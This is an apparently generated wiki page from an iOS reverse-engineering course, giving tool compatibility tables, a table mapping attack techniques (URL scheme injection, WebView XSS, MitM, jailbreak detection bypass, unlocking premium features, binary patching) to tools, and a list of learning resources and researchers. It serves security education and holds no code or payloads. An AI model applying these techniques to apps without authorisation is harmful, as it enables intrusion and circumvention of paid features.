| Tool | iOS 8-9 | iOS 10.x | iOS 11.x | iOS 12.x | iOS 13.x |
|------|---------|----------|----------|----------|----------|
| Clutch | ✓ | ✓ | ✗ | ✗ | ✗ |
| bfinject | ✗ | ✗ | ✓ | ✗ | ✗ |
| frida-ios-dump | ✗ | ✗ | ✗ | ✓ | ✗ |
| Bagbak | ✓ | ✓ | ✓ | ✓ | ✓ |

Sources: [Module-2/README.md:9-15]()

## Common Attack Techniques and Required Tools

This table maps specific attack techniques to the tools needed to execute them:

| Attack Technique | Primary Tool | Supporting Tools | Description |
|------------------|--------------|------------------|-------------|
| URL Scheme Injection | Hopper/Ghidra | Cydia Impactor | Exploiting custom URL schemes to execute code or access sensitive data |
| XSS in WebViews | Browser | Hopper/Ghidra | Injecting JavaScript into WebViews to access local files |
| MitM Attack | Bettercap | - | Intercepting network traffic by exploiting vulnerable TLS implementations |
| Jailbreak Detection Bypass | Cycript/Frida | Hopper/Ghidra | Manipulating runtime behavior to circumvent jailbreak detection |
| Enabling Pro Features | Frida | Hopper/Ghidra | Modifying local storage or runtime behavior to enable premium functionality |
| Binary Patching | Hopper | - | Modifying the application binary to change functionality |

Sources: [Module-4/README.md:33-67](), [Module-4/README.md:71-146](), [Module-4/README.md:149-225](), [Module-4/README.md:227-343](), [Module-4/README.md:344-480]()

## Conclusion

The tools described in this reference document form a comprehensive toolkit for iOS application reverse engineering. Each plays a specialized role in the process of analyzing, understanding, and manipulating iOS applications. Mastering these tools provides the technical foundation needed to thoroughly assess iOS application security posture, identify vulnerabilities, and understand the inner workings of iOS applications.

For practical applications and specific examples of using these tools to identify vulnerabilities, refer to the detailed exercises in [Dynamic Analysis and Exploitation](#3.3).

Sources: [Module-4/README.md:483-486]()

---

# Page: Additional Resources

# Additional Resources

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [Final-Thoughts.md](Final-Thoughts.md)
- [Resources.md](Resources.md)

</details>



## Purpose and Scope

This page provides a curated collection of external resources for further learning about iOS security and reverse engineering. These resources complement the materials covered in this course and will help you deepen your knowledge in specific areas of iOS security. For information about the tools used throughout the iOS reverse engineering process, see [Tools Reference](#5).

## Recommended Learning Resources

The iOS security landscape is constantly evolving. The following resources are recommended by iOS security professionals and will help you stay current with the latest techniques, vulnerabilities, and defenses.

### Books and In-depth Materials

Books provide comprehensive knowledge and detailed explanations that are invaluable for building a strong foundation in iOS security.

| Resource | Author | Description | Focus Areas |
|----------|--------|-------------|------------|
| iOS and macOS Internals, Volumes I, II & III | Jonathan Levin | Comprehensive exploration of iOS and macOS internals | Operating system architecture, Security mechanisms |
| Beginner's Guide to Exploitation on ARM, Volumes I & II | Billy Ellis | Introduction to ARM exploitation techniques | ARM assembly, Exploitation fundamentals |
| Hacking iOS Applications (PDF) | Security Innovation | Guide to iOS application security testing | Vulnerability discovery, Exploitation techniques |

### Blogs and Online Resources

Blogs offer up-to-date information and practical tutorials on emerging security topics.

| Resource | Author | Focus Areas |
|----------|--------|------------|
| Ivan Rodriguez's Blog | Ivan Rodriguez | iOS security, Reverse engineering techniques |
| Sarah Edwards' Blog | Sarah Edwards | iOS/macOS forensics, Security analysis |
| Allyson O'Malley's Blog | Allyson O'Malley | Mobile application security |
| NowSecure's Blog | NowSecure | Mobile security research, Vulnerability reports |

### Video Resources and Conferences

Visual learning materials and conference recordings provide demonstrations of techniques and tools.

| Resource | Description |
|----------|-------------|
| Kristina Balaam's YouTube mini-series | Introduction to Android APK reverse engineering (similar concepts apply to iOS) |
| Objective by the Sea | Conference focused on macOS and iOS security |

Sources: [Resources.md:3-15]()

## Learning Pathways for iOS Security

The diagram below illustrates suggested learning pathways based on your experience level and areas of interest within iOS security.

```mermaid
flowchart TD
    subgraph "Learning Paths by Experience Level"
        Start["Start Here"]
        
        B["Beginner"]
        I["Intermediate"]
        A["Advanced"]
        
        Start --> B
        B --> I
        I --> A
        
        subgraph "Beginner Resources"
            B1["Security Innovation: 
                Hacking iOS Applications"]
            B2["Billy Ellis: Beginner's Guide 
                to Exploitation on ARM Vol I"]
            B3["Kristina Balaam's YouTube 
                Reverse Engineering Series"]
        end
        
        subgraph "Intermediate Resources"
            I1["Jonathan Levin: iOS and 
                macOS Internals Vol I"]
            I2["Billy Ellis: Beginner's Guide 
                to Exploitation on ARM Vol II"]
            I3["NowSecure's Blog: 
                Vulnerability Research"]
        end
        
        subgraph "Advanced Resources"
            A1["Jonathan Levin: iOS and 
                macOS Internals Vol II & III"]
            A2["Objective by the Sea 
                Conference Materials"]
            A3["Ivan Rodriguez & Allyson O'Malley: 
                Advanced Exploitation Techniques"]
        end
        
        B --> B1 & B2 & B3
        I --> I1 & I2 & I3
        A --> A1 & A2 & A3
    end
```

Sources: [Resources.md:3-15]()

## iOS Security Domains and Resource Mapping

This diagram maps specific resources to the different domains of iOS security covered in this course, helping you identify which resources are most relevant for your areas of interest.

```mermaid
graph TD
    subgraph "iOS Security Domains"
        D1["Environment Setup"]
        D2["Application Decryption"]
        D3["Static Analysis"]
        D4["Dynamic Analysis"]
        D5["Binary Patching"]
        D6["Jailbreak Detection Bypass"]
    end
    
    subgraph "Resources by Domain"
        R1["Ivan Rodriguez's Blog"]
        R2["Jonathan Levin's Books"]
        R3["Security Innovation Guide"]
        R4["Billy Ellis's ARM Books"]
        R5["NowSecure's Blog"]
        R6["Objective by the Sea"]
        R7["Sarah Edwards's Blog"]
        R8["Allyson O'Malley's Blog"]
    end
    
    D1 --- R1
    D1 --- R2
    D1 --- R3
    
    D2 --- R1
    D2 --- R2
    D2 --- R5
    
    D3 --- R1
    D3 --- R2
    D3 --- R3
    D3 --- R7
    
    D4 --- R1
    D4 --- R3
    D4 --- R5
    D4 --- R8
    
    D5 --- R2
    D5 --- R4
    D5 --- R6
    
    D6 --- R1
    D6 --- R4
    D6 --- R5
    D6 --- R8
```

Sources: [Resources.md:3-15]()

## Community Engagement

The iOS security community is active and collaborative. Engaging with the community can accelerate your learning and help you stay updated on the latest developments.

### Bug Bounty Programs

As mentioned in the course's final thoughts, applying your knowledge to responsible vulnerability disclosure can be rewarding through various bug bounty platforms:

- HackerOne
- Bugcrowd
- Synack

These platforms offer opportunities to test your skills on real applications, contribute to security improvement, and potentially be invited to private programs.

Sources: [Final-Thoughts.md:7-7]()

### Social Media and Community Engagement

Many iOS security researchers actively share knowledge and research on social media. Following the authors of the resources listed on this page is a good starting point. Most of the researchers can be found on Twitter (X):

| Researcher | Twitter Handle |
|------------|---------------|
| Ivan Rodriguez | @ivRodriguezCA |
| Sarah Edwards | @iamevltwin |
| Jonathan Levin | @morpheus______ |
| Billy Ellis | @bellis1000 |
| Kristina Balaam | @chmodxx_ |
| Allyson O'Malley | @ally_o_malley |
| Patrick Wardle | @patrickwardle |
| NowSecure | @nowsecuremobile |
| Security Innovation | @SecInnovation |

Sources: [Resources.md:5-13]()

## Continuous Learning Strategy

As iOS security is a rapidly evolving field, adopting a continuous learning strategy is essential. The following approach is recommended:

1. **Build fundamentals** using books and comprehensive materials
2. **Stay current** by following blogs and researchers on social media
3. **Apply knowledge** through practical exercises and bug bounty programs
4. **Share your findings** with the community
5. **Contribute to open source** security tools and resources

```mermaid
graph LR
    subgraph "Continuous Learning Cycle"
        A["Build Fundamentals"] --> B["Apply Knowledge"]
        B --> C["Stay Current"]
        C --> D["Share Findings"]
        D --> A
    end
    
    subgraph "Learning Resources Types"
        R1["Books & Comprehensive Guides"]
        R2["Blogs & Articles"]
        R3["Conferences & Videos"]
        R4["Practical Exercises"]
        R5["Community Engagement"]
    end
    
    A --- R1
    A --- R3
    B --- R4
    C --- R2
    C --- R3
    D --- R5
```

Sources: [Final-Thoughts.md:3-13]()

## Contributing Additional Resources

This resource list is not exhaustive. If you discover valuable resources that should be added to this page, please consider contributing to this open-source project. As mentioned in the course's final thoughts, sharing knowledge is encouraged as long as proper attribution is given.

Sources: [Final-Thoughts.md:11-13](), [Resources.md:15-15]()